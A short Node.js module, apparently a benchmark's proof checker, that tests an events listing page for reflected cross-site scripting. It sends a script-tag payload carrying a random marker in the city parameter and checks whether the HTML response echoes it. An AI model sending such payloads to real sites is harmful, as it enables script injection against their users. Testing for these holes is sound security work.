const crypto = require('node:crypto');

module.exports = {
  async prove({ baseUrl }) {
    const honest = await (await fetch(`${baseUrl}/events?city=Leeds`)).text();
    if (!honest.includes('Spring meetup')) throw new Error('listing does not work');
    const payload = `<script>window.m="${crypto.randomBytes(6).toString('hex')}"</script>`;
    const res = await fetch(`${baseUrl}/events?city=${encodeURIComponent(payload)}`);
    return res.headers.get('content-type').includes('text/html') && (await res.text()).includes(payload);
  },
};
